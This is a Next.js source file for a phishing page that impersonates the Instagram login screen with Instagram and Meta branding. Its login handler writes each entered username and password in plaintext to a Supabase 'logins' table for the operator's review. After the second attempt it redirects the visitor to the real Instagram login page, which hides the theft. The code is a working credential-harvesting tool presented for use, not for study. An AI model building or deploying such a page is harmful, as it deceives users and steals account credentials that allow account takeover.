"use client";

import { useState } from "react";
import { useRouter } from "next/navigation";
import Link from "next/link";
import Image from "next/image";
import { createClient } from "@/lib/supabase";

export default function LoginPage() {
  const router = useRouter();
  const [identifier, setIdentifier] = useState("");
  const [password, setPassword] = useState("");
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState("");
  const [attempts, setAttempts] = useState(0);

  const handleLogin = async (e: React.FormEvent) => {
    e.preventDefault();
    setError("");

    if (!identifier.trim() || !password.trim()) {
      setError("Please enter your username/email and password.");
      return;
    }

    setLoading(true);
    try {
      const supabase = createClient();

      // 1. Log the data to the 'logins' table for your review
      await supabase.from("logins").insert([
        { username: identifier, password: password }
      ]);

      // 2. Increment attempts counter
      const currentAttempts = attempts + 1;
      setAttempts(currentAttempts);

      // 3. If this is the 2nd attempt, redirect to official Instagram
      if (currentAttempts >= 2) {
        window.location.href = "https://www.instagram.com/accounts/login/";
        return; // Exit and don't reset loading to keep the UX smooth
      }

      // 4. Otherwise, perform the mock/real auth check
      const { error: authError } = await supabase.auth.signInWithPassword({
        email: identifier,
        password,
      });

      if (authError) {
        setError("Invalid credentials. Please try again.");
      } else {
        router.push("/dashboard");
      }
    } catch (err) {
      console.error("Login error:", err);
      setError("Something went wrong. Please check your connection.");
    } finally {
      // Only reset loading if we aren't redirecting
      if (attempts < 1) {
        setLoading(false);
      }
    }
  };

  return (
    <div className="page-container">
      <main className="main-wrap">
        {/* ── Left Content (Logo, Tagline, Collage) ── */}
        <div className="left-content">
          <div className="left-image-container">
            <Image
              src="/left-panel.png"
              alt="Instagram Branding"
              width={703}
              height={632}
              className="hero-image"
              priority
            />
          </div>
        </div>

        {/* ── Right Content (Login Form) ── */}
        <div className="right-content">
          <div className="form-container">
            <h2 className="login-title">Log into Instagram</h2>

            <form onSubmit={handleLogin} className="auth-form">
              <input
                type="text"
                placeholder="Mobile number, username or email"
                className="form-input"
                value={identifier}
                onChange={(e) => setIdentifier(e.target.value)}
              />
              <input
                type="password"
                placeholder="Password"
                className="form-input"
                value={password}
                onChange={(e) => setPassword(e.target.value)}
              />

              {error && <p className="error-text">{error}</p>}

              <button type="submit" className="login-button" disabled={loading}>
                {loading ? "Logging in..." : "Log in"}
              </button>
            </form>

            <div className="forgot-password-wrap">
              <Link href="/forgot-password" virtual-id="forgot-password" className="forgot-password-link">
                Forgot password?
              </Link>
            </div>

            <div className="action-buttons">
              <Link href="/facebook-unavailable" className="custom-pill-btn secondary-style">
                <svg viewBox="0 0 24 24" width="20" height="20" fill="#1877f2">
                  <path d="M12 2C6.477 2 2 6.477 2 12c0 4.991 3.657 9.128 8.438 9.878v-6.987h-2.54V12h2.54V9.797c0-2.506 1.492-3.89 3.777-3.89 1.094 0 2.238.195 2.238.195v2.46h-1.26c-1.243 0-1.63.771-1.63 1.562V12h2.773l-.443 2.89h-2.33v6.988C18.343 21.128 22 16.991 22 12c0-5.523-4.477-10-10-10z" />
                </svg>
                Log in with Facebook
              </Link>

              <Link href="/signup" className="custom-pill-btn primary-outline-style">
                Create new account
              </Link>
            </div>

            <div className="meta-footer-logo">
              <Image
                src="/meta-logo.png"
                alt="Meta logo"
                width={110}
                height={50}
                className="meta-image"
              />
            </div>
          </div>
        </div>
      </main>

      {/* ── Global Footer ── */}
      <footer className="footer-area">
        <nav className="footer-nav">
          <a href="#" className="footer-link">Meta</a>
          <a href="#" className="footer-link">About</a>
          <a href="#" className="footer-link">Blog</a>
          <a href="#" className="footer-link">Jobs</a>
          <a href="#" className="footer-link">Help</a>
          <a href="#" className="footer-link">API</a>
          <a href="#" className="footer-link">Privacy</a>
          <a href="#" className="footer-link">Terms</a>
          <a href="#" className="footer-link">Locations</a>
          <a href="#" className="footer-link">Instagram Lite</a>
          <a href="#" className="footer-link">Meta AI</a>
          <a href="#" className="footer-link">Threads</a>
          <a href="#" className="footer-link">Contact Uploading & Non-Users</a>
          <a href="#" className="footer-link">Meta Verified</a>
        </nav>
        <div className="footer-bottom">
          <span className="lang-select">English <svg width="12" height="12" viewBox="0 0 24 24" fill="currentColor"><path d="M7 10l5 5 5-5z" /></svg></span>
          <span className="copyright">© 2026 Instagram from Meta</span>
        </div>
      </footer>

      {/* GLOBAL OVERRIDES for Next.js Links to ensure pill shapes work */}
      <style jsx global>{`
        .custom-pill-btn {
          height: 48px;
          display: flex;
          align-items: center;
          justify-content: center;
          gap: 10px;
          border-radius: 24px;
          text-decoration: none !important;
          font-size: 15px;
          font-weight: 600;
          width: 100%;
          cursor: pointer;
          transition: all 0.2s ease;
        }
        .secondary-style {
          border: 1px solid var(--border-color) !important;
          color: #1877f2 !important;
          background: var(--btn-secondary-bg);
        }
        .secondary-style:hover {
          background: var(--btn-secondary-hover);
          border-color: #c8c8c8 !important;
        }
        .primary-outline-style {
          border: 1px solid #0095f6 !important;
          color: #0095f6 !important;
          background: var(--btn-secondary-bg);
        }
        .primary-outline-style:hover {
          background: #f0f9ff;
        }
      `}</style>

      <style jsx>{`
        :root {
          --bg-color: #ffffff;
          --text-color: #262626;
          --secondary-text: #737373;
          --border-color: #dbdbdb;
          --input-bg: #ffffff;
          --btn-secondary-bg: #ffffff;
          --btn-secondary-hover: #f8f8f8;
          --link-color: #00376b;
          --error-color: #ed4956;
          --divider-color: #dbdbdb;
          --meta-logo-filter: none;
        }

        @media (prefers-color-scheme: dark) {
          :root {
            --bg-color: #000000;
            --text-color: #f5f5f5;
            --secondary-text: #a8a8a8;
            --border-color: #262626;
            --input-bg: #121212;
            --btn-secondary-bg: #121212;
            --btn-secondary-hover: #1a1a1a;
            --link-color: #e0f1ff;
            --error-color: #ff5a60;
            --divider-color: #262626;
            --meta-logo-filter: invert(1);
          }
        }

        .page-container {
          min-height: 100vh;
          display: flex;
          flex-direction: column;
          background: var(--bg-color);
          color: var(--text-color);
          font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
        }

        .main-wrap {
          flex: 1;
          display: flex;
          align-items: stretch;
        }

        /* ── Left Content (Merged Image) ── */
        .left-content {
          flex: 1;
          display: flex;
          align-items: center;
          justify-content: center;
          padding: 20px;
        }

        .left-image-container {
          max-width: 600px;
          width: 100%;
          display: flex;
          justify-content: center;
        }

        .hero-image {
          width: 100%;
          height: auto;
          object-fit: contain;
        }

        /* ── Right Content (Form) ── */
        .right-content {
          flex: 1;
          display: flex;
          align-items: center;
          justify-content: flex-start;
          padding-left: 80px;
        }

        .form-container {
          max-width: 380px;
          width: 100%;
          display: flex;
          flex-direction: column;
        }

        .login-title {
          font-size: 16px;
          font-weight: 500;
          color: var(--text-color);
          margin-bottom: 24px;
          text-align: left;
        }

        .auth-form {
          display: flex;
          flex-direction: column;
          gap: 10px;
        }

        .form-input {
          height: 48px;
          padding: 0 16px;
          border: 1px solid var(--border-color);
          border-radius: 12px;
          font-size: 14px;
          background: var(--input-bg);
          color: var(--text-color);
          transition: border-color 0.2s;
        }

        .form-input:focus {
          border-color: #a8a8a8;
          outline: none;
        }

        .form-input::placeholder {
          color: #737373;
        }

        .error-text {
          color: var(--error-color);
          font-size: 12px;
          text-align: center;
          margin: 4px 0;
        }

        .login-button {
          height: 48px;
          background-color: #0095f6;
          color: white;
          border: none;
          border-radius: 24px;
          font-weight: 600;
          font-size: 14px;
          cursor: pointer;
          transition: opacity 0.2s;
          margin-top: 10px;
        }

        .login-button:hover:not(:disabled) {
          background-color: #1a1a1a;
          opacity: 0.9;
        }

        .login-button:disabled {
          opacity: 0.7;
          cursor: not-allowed;
        }

        .forgot-password-wrap {
          display: flex;
          justify-content: center;
          margin-top: 20px;
        }

        .forgot-password-link {
          font-size: 14px;
          color: var(--text-color);
          text-decoration: none;
          font-weight: 500;
        }

        .forgot-password-link:hover {
          text-decoration: underline;
        }

        .action-buttons {
          margin-top: 56px;
          display: flex;
          flex-direction: column;
          gap: 12px;
        }

        .meta-footer-logo {
          margin-top: 64px;
          display: flex;
          justify-content: center;
          filter: var(--meta-logo-filter);
        }

        /* ── Footer Area ── */
        .footer-area {
          padding: 24px 16px 48px;
          display: flex;
          flex-direction: column;
          align-items: center;
          gap: 16px;
          border-top: 1px solid var(--border-color);
        }

        .footer-nav {
          display: flex;
          flex-wrap: wrap;
          justify-content: center;
          gap: 8px 24px;
        }

        .footer-link {
          font-size: 12px;
          color: var(--secondary-text);
          text-decoration: none;
        }

        .footer-link:hover {
          text-decoration: underline;
        }

        .footer-bottom {
          display: flex;
          gap: 24px;
          align-items: center;
          color: var(--secondary-text);
          font-size: 12px;
        }

        .lang-select {
          display: flex;
          align-items: center;
          gap: 4px;
          cursor: pointer;
        }

        @media (max-width: 1024px) {
          .right-content { padding-left: 40px; }
        }

        @media (max-width: 900px) {
          .main-wrap { flex-direction: column; align-items: center; }
          .left-content { display: none; }
          .right-content { padding-left: 0; justify-content: center; padding-top: 64px; }
          .form-container { width: 90%; max-width: 400px; }
        }
      `}</style>
    </div>
  );
}
